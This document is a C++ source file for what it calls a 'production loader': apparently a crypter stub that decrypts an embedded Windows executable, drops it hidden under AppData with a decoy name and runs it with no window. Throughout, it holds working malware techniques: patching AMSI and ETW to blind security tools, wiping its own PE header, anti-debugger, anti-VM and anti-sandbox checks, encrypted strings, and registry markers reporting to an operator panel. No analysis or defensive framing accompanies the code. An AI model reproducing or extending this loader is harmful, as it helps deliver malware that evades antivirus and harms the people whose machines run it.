// exe_loader.cpp - production loader. Silent, drop and run.
// Every literal that survives to the binary lives encrypted in EncryptedStrings
// and is decoded at use site; only the 32-byte seed exists as raw bytes.
#include <windows.h>
#include <string>
#include <vector>
#include <random>
#include <shlobj.h>
#include <tlhelp32.h>
#include <cstdint>

// EMBEDDED_EXE_DATA_PLACEHOLDER

// PROTECTION_TOGGLES_START
// ANTI_DEBUG_TOGGLE
// ANTI_VM_TOGGLE
// ANTI_SANDBOX_TOGGLE
// BYPASS_AMSI_TOGGLE
// PATCH_ETW_TOGGLE
// PROTECTION_TOGGLES_END

struct EncryptedStrings {
    // build identity
    const std::string REGISTRY_KEY_PATH = "ENCRYPTED_REGISTRY_KEY_PATH";
    const std::string REGISTRY_VALUE_AUTHENTICATION = "ENCRYPTED_REGISTRY_VALUE_AUTHENTICATION";
    const std::string REGISTRY_VALUE_BUILD_ID = "ENCRYPTED_REGISTRY_VALUE_BUILD_ID";
    const std::string AUTHENTICATION = "ENCRYPTED_AUTHENTICATION";
    const std::string BUILD_ID = "ENCRYPTED_BUILD_ID";
    const std::string DECRYPTION_KEY = "ENCRYPTED_DECRYPTION_KEY";

    // modules and exports
    const std::string NTDLL_DLL = "ENCRYPTED_NTDLL_DLL";
    const std::string AMSI_DLL = "ENCRYPTED_AMSI_DLL";
    const std::string ETW_EVENT_WRITE = "ENCRYPTED_ETW_EVENT_WRITE";
    const std::string AMSI_SCAN_BUFFER = "ENCRYPTED_AMSI_SCAN_BUFFER";

    // environment probes
    const std::string EXPLORER_EXE = "ENCRYPTED_EXPLORER_EXE";
    const std::string DRIVE_C = "ENCRYPTED_DRIVE_C";

    // path and name pieces
    const std::string BACKSLASH = "ENCRYPTED_BACKSLASH";
    const std::string QUOTE = "ENCRYPTED_QUOTE";
    const std::string DOT = "ENCRYPTED_DOT";
    const std::string UNDERSCORE = "ENCRYPTED_UNDERSCORE";
    const std::string EXT_EXE = "ENCRYPTED_EXT_EXE";
    const std::string LETTER_A = "ENCRYPTED_LETTER_A";

    // cover names for the dropped payload
    const std::string NAME_1 = "ENCRYPTED_NAME_1";
    const std::string NAME_2 = "ENCRYPTED_NAME_2";
    const std::string NAME_3 = "ENCRYPTED_NAME_3";
    const std::string NAME_4 = "ENCRYPTED_NAME_4";
    const std::string NAME_5 = "ENCRYPTED_NAME_5";
    const std::string NAME_6 = "ENCRYPTED_NAME_6";
};
static EncryptedStrings ES;

// ---------------------------------------------------------------------------
// 32 raw bytes, no text. Must match $seedKey in stub-builder.php.
static const unsigned char kSeedBytes[32] = {
    0xF7, 0x8A, 0xDA, 0x33, 0xE5, 0x2A, 0x6D, 0xE1,
    0xFE, 0x9C, 0xB9, 0x11, 0x7F, 0x56, 0x41, 0x51,
    0x73, 0xDB, 0x22, 0x00, 0x03, 0x48, 0x32, 0xC3,
    0xCD, 0x33, 0x50, 0xF7, 0xEE, 0x84, 0xE0, 0x3A
};

static const std::string& SeedKey() {
    static const std::string seed((const char*)kSeedBytes, sizeof(kSeedBytes));
    return seed;
}

std::string DecryptString(const std::string& encrypted, const std::string& key) {
    if (key.empty()) return std::string();
    std::string decrypted;
    decrypted.reserve(encrypted.size() / 4);

    for (size_t i = 0; i < encrypted.size(); ) {
        if (encrypted[i] == '\\' && i + 3 < encrypted.size() &&
            (encrypted[i + 1] == 'x' || encrypted[i + 1] == 'X')) {
            int hi = 0, lo = 0;
            bool ok = true;
            for (int k = 0; k < 2; k++) {
                char c = encrypted[i + 2 + k];
                int v;
                if (c >= '0' && c <= '9') v = c - '0';
                else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
                else { ok = false; v = 0; }
                if (k == 0) hi = v; else lo = v;
            }
            if (!ok) { decrypted.push_back(encrypted[i]); i++; continue; }
            unsigned char byte = (unsigned char)((hi << 4) | lo);
            // PHP stores (plain ^ key) + 1 wrapping at 256, so 0x00 means 0xFF
            unsigned char xored = byte ? (unsigned char)(byte - 1) : (unsigned char)0xFF;
            unsigned char plain = (unsigned char)(xored ^ (unsigned char)key[decrypted.size() % key.size()]);
            decrypted.push_back((char)plain);
            i += 4;
        } else {
            decrypted.push_back(encrypted[i]);
            i++;
        }
    }
    return decrypted;
}

std::string DecryptString(const std::string& encrypted) {
    return DecryptString(encrypted, SeedKey());
}

// wide view of an encrypted string; every literal here is ASCII, so a byte copy widens exactly
std::wstring W(const std::string& encrypted) {
    std::string plain = DecryptString(encrypted);
    return std::wstring(plain.begin(), plain.end());
}

std::wstring W(const std::string& encrypted, const std::string& key) {
    std::string plain = DecryptString(encrypted, key);
    return std::wstring(plain.begin(), plain.end());
}

std::vector<uint8_t> DecryptExeData(const std::vector<uint8_t>& encryptedData, const std::string& key) {
    std::vector<uint8_t> out(encryptedData.size());
    if (key.empty()) return out;
    for (size_t i = 0; i < encryptedData.size(); i++) {
        out[i] = (uint8_t)(encryptedData[i] ^ (uint8_t)key[i % key.size()]);
    }
    return out;
}

// ---------------------------------------------------------------------------
void PatchMem(void* address, const std::vector<uint8_t>& bytes) {
    if (!address || bytes.empty()) return;
    DWORD old = 0;
    if (!VirtualProtect(address, bytes.size(), PAGE_EXECUTE_READWRITE, &old)) return;
    memcpy(address, bytes.data(), bytes.size());
    VirtualProtect(address, bytes.size(), old, &old);
    FlushInstructionCache(GetCurrentProcess(), address, bytes.size());
}

void BypassAMSI() {
    if (!enable_bypass_amsi) return;
    std::string sAmsi = DecryptString(ES.AMSI_DLL);
    HMODULE hAmsi = LoadLibraryA(sAmsi.c_str());
    if (!hAmsi) return;
    std::string sFunc = DecryptString(ES.AMSI_SCAN_BUFFER);
    void* pAmsiScanBuffer = (void*)GetProcAddress(hAmsi, sFunc.c_str());
    if (!pAmsiScanBuffer) return;
    std::vector<uint8_t> patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; // eax=E_INVALIDARG; ret
    PatchMem(pAmsiScanBuffer, patch);
}

void PatchETW() {
    if (!enable_patch_etw) return;
    std::string sNtdll = DecryptString(ES.NTDLL_DLL);
    HMODULE hNtdll = LoadLibraryA(sNtdll.c_str());
    if (!hNtdll) return;
    std::string sFunc = DecryptString(ES.ETW_EVENT_WRITE);
    void* pEtwEventWrite = (void*)GetProcAddress(hNtdll, sFunc.c_str());
    if (!pEtwEventWrite) return;
    std::vector<uint8_t> patch = { 0x33, 0xC0, 0xC3 }; // xor eax,eax; ret
    PatchMem(pEtwEventWrite, patch);
}

void wipe_pe_header() {
    LPVOID base = (LPVOID)GetModuleHandleA(nullptr);
    if (!base) return;
    DWORD old = 0;
    if (!VirtualProtect(base, 0x1000, PAGE_READWRITE, &old)) return;
    memset(base, 0, 0x1000);
    VirtualProtect(base, 0x1000, old, &old);
}

void SleepObfuscated(DWORD milliseconds) {
    DWORD chunk = 100;
    DWORD chunks = milliseconds / chunk;
    DWORD rest = milliseconds % chunk;
    for (DWORD i = 0; i < chunks; i++) {
        Sleep(chunk);
        volatile int dummy = 0;
        for (int j = 0; j < 100; j++) dummy += j;
    }
    if (rest) Sleep(rest);
}

// ---------------------------------------------------------------------------
static uintptr_t _ReadTeb() {
#if defined(_MSC_VER)
    return (uintptr_t)__readgsqword(0x30);
#else
    uintptr_t t = 0;
    __asm__ volatile ("movq %%gs:0x30, %0" : "=r"(t));
    return t;
#endif
}

bool IsDebuggerPresentCheck() {
    if (!enable_anti_debug) return false;
    if (IsDebuggerPresent()) return true;

    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote) return true;

    BYTE* teb = (BYTE*)(uintptr_t)_ReadTeb();
    BYTE* peb = teb ? *(BYTE**)(teb + 0x60) : NULL;
    if (!peb) return false;
    if (peb[0x02]) return true;
    if (*(DWORD*)(peb + 0xBC) & 0x70) return true;   // FLG_HEAP_* set by a debugger

    void* heap = *(void**)(peb + 0x30);
    if (heap) {
        DWORD forceFlags = *(DWORD*)((BYTE*)heap + 0x74);
        if (forceFlags != 0) return true;
    }
    return false;
}

bool IsVMOrSandbox() {
    if (enable_anti_vm) {
        SYSTEM_INFO si;
        GetSystemInfo(&si);
        if (si.dwNumberOfProcessors < 2) return true;

        MEMORYSTATUSEX ms;
        ms.dwLength = sizeof(ms);
        if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return true;

        ULARGE_INTEGER freeBytes, totalBytes, totalFree;
        std::string drive = DecryptString(ES.DRIVE_C);
        if (GetDiskFreeSpaceExA(drive.c_str(), &freeBytes, &totalBytes, &totalFree)) {
            if (totalBytes.QuadPart < (60ULL * 1024 * 1024 * 1024)) return true;
        }
    }

    if (enable_anti_sandbox) {
        int width = GetSystemMetrics(SM_CXSCREEN);
        int height = GetSystemMetrics(SM_CYSCREEN);
        if (width <= 800 && height <= 600) return true;

        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe;
            ZeroMemory(&pe, sizeof(pe));
            pe.dwSize = sizeof(pe);
            int n = 0;
            if (Process32FirstW(snap, &pe)) {
                do { n++; } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
            if (n < 20) return true;
        }
    }
    return false;
}

bool IsParentProcessExplorer() {
    std::wstring explorer = W(ES.EXPLORER_EXE);

    DWORD ppid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32W pe;
    ZeroMemory(&pe, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == GetCurrentProcessId()) { ppid = pe.th32ParentProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (!ppid) return false;

    bool ok = false;
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == ppid) { ok = (wcscmp(pe.szExeFile, explorer.c_str()) == 0); break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return ok;
}

// ---------------------------------------------------------------------------
static HKEY OpenRegistryKey(const std::string& keyPath, REGSAM access) {
    int kn = MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, NULL, 0);
    if (kn <= 0) return NULL;
    std::vector<wchar_t> wideKey(kn);
    MultiByteToWideChar(CP_UTF8, 0, keyPath.c_str(), -1, wideKey.data(), kn);

    HKEY hKey = NULL;
    LONG r = RegCreateKeyExW(HKEY_CURRENT_USER, wideKey.data(), 0, NULL,
                             REG_OPTION_NON_VOLATILE, access, NULL, &hKey, NULL);
    return (r == ERROR_SUCCESS) ? hKey : NULL;
}

bool WriteRegistryValue(const std::string& valueCipher, const std::string& data) {
    std::string keyPath = DecryptString(ES.REGISTRY_KEY_PATH);
    std::string valueName = DecryptString(valueCipher);

    HKEY hKey = OpenRegistryKey(keyPath, KEY_WRITE);
    if (!hKey) return false;

    int vn = MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, NULL, 0);
    if (vn <= 0) { RegCloseKey(hKey); return false; }
    std::vector<wchar_t> wideValue(vn);
    MultiByteToWideChar(CP_UTF8, 0, valueName.c_str(), -1, wideValue.data(), vn);

    int dn = MultiByteToWideChar(CP_UTF8, 0, data.c_str(), -1, NULL, 0);
    if (dn <= 0) { RegCloseKey(hKey); return false; }
    std::vector<wchar_t> wideData(dn);
    MultiByteToWideChar(CP_UTF8, 0, data.c_str(), -1, wideData.data(), dn);

    LONG r = RegSetValueExW(hKey, wideValue.data(), 0, REG_SZ, (const BYTE*)wideData.data(),
                            (DWORD)((wideData.size() - 1) * sizeof(wchar_t)));
    RegCloseKey(hKey);
    return r == ERROR_SUCCESS;
}

bool WriteAuthToRegistry(const std::string& auth) {
    return WriteRegistryValue(ES.REGISTRY_VALUE_AUTHENTICATION, auth);
}

bool WriteBuildIDToRegistry(const std::string& BuildID) {
    return WriteRegistryValue(ES.REGISTRY_VALUE_BUILD_ID, BuildID);
}

// ---------------------------------------------------------------------------
std::wstring GenerateRandomFilename() {
    static const std::string* names[] = {
        &ES.NAME_1, &ES.NAME_2, &ES.NAME_3, &ES.NAME_4, &ES.NAME_5, &ES.NAME_6
    };
    const int count = (int)(sizeof(names) / sizeof(names[0]));

    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> pick(0, count - 1);
    std::wstring base = W(*names[pick(gen)]);

    std::wstring dot = W(ES.DOT);
    std::wstring underscore = W(ES.UNDERSCORE);
    std::wstring ext = W(ES.EXT_EXE);
    std::wstring letterA = W(ES.LETTER_A);

    std::uniform_int_distribution<> ch(0, 25);
    std::wstring suffix;
    for (int i = 0; i < 6; i++) suffix.push_back((wchar_t)(letterA[0] + ch(gen)));

    size_t at = base.find_last_of(dot[0]);
    if (at == std::wstring::npos) at = base.size();
    return base.substr(0, at) + underscore + suffix + ext;
}

bool DropAndRun(const std::vector<uint8_t>& data, bool hidden) {
    if (data.size() < 2 || data[0] != 'M' || data[1] != 'Z') return false;

    std::wstring backslash = W(ES.BACKSLASH);
    std::wstring quote = W(ES.QUOTE);
    std::wstring ext = W(ES.EXT_EXE);

    wchar_t localApp[MAX_PATH];
    std::wstring dir;
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localApp))) {
        dir = std::wstring(localApp) + backslash;

        std::wstring letterA = W(ES.LETTER_A);
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> ch(0, 25);
        std::wstring sub;
        for (int i = 0; i < 8; i++) sub.push_back((wchar_t)(letterA[0] + ch(gen)));
        dir += sub;
        CreateDirectoryW(dir.c_str(), NULL);
    } else {
        wchar_t tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        dir = std::wstring(tmp);
        if (!dir.empty() && dir.back() == backslash[0]) dir.pop_back();
    }
    (void)ext;

    std::wstring exePath = dir + backslash + GenerateRandomFilename();

    HANDLE hFile = CreateFileW(exePath.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    BOOL wok = WriteFile(hFile, data.data(), (DWORD)data.size(), &written, NULL);
    CloseHandle(hFile);
    if (!wok || written != data.size()) return false;

    if (hidden) SetFileAttributesW(exePath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

    std::wstring cmd = quote + exePath + quote;
    STARTUPINFOW si;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    ZeroMemory(&pi, sizeof(pi));

    BOOL ok = CreateProcessW(exePath.c_str(), (LPWSTR)cmd.c_str(), NULL, NULL, FALSE,
                             CREATE_NO_WINDOW, NULL, dir.c_str(), &si, &pi);
    if (!ok) return false;

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

// ---------------------------------------------------------------------------
int main(int argc, char* argv[]) {
    (void)argc; (void)argv;

    std::string key = DecryptString(ES.DECRYPTION_KEY);
    std::string auth = DecryptString(ES.AUTHENTICATION);
    std::string BuildID = DecryptString(ES.BUILD_ID);
    if (key.empty() || auth.empty() || BuildID.empty()) return 1;

    // owner id goes in first: the panel readback proves the stub ran, gates or not
    WriteAuthToRegistry(auth);
    WriteBuildIDToRegistry(BuildID);

    PatchETW();
    BypassAMSI();
    wipe_pe_header();

    if (IsDebuggerPresentCheck()) return 1;
    if (IsVMOrSandbox()) return 1;

    if (!IsParentProcessExplorer()) SleepObfuscated(3000);
    SleepObfuscated(1000);

    std::vector<uint8_t> plain = DecryptExeData(embedded_exe_data, key);
    if (plain.size() < 0x200 || plain[0] != 'M' || plain[1] != 'Z') {
        if (!plain.empty()) ZeroMemory(plain.data(), plain.size());
        return 1;
    }

    bool launched = DropAndRun(plain, true);

    ZeroMemory(plain.data(), plain.size());
    return launched ? 0 : 1;
}
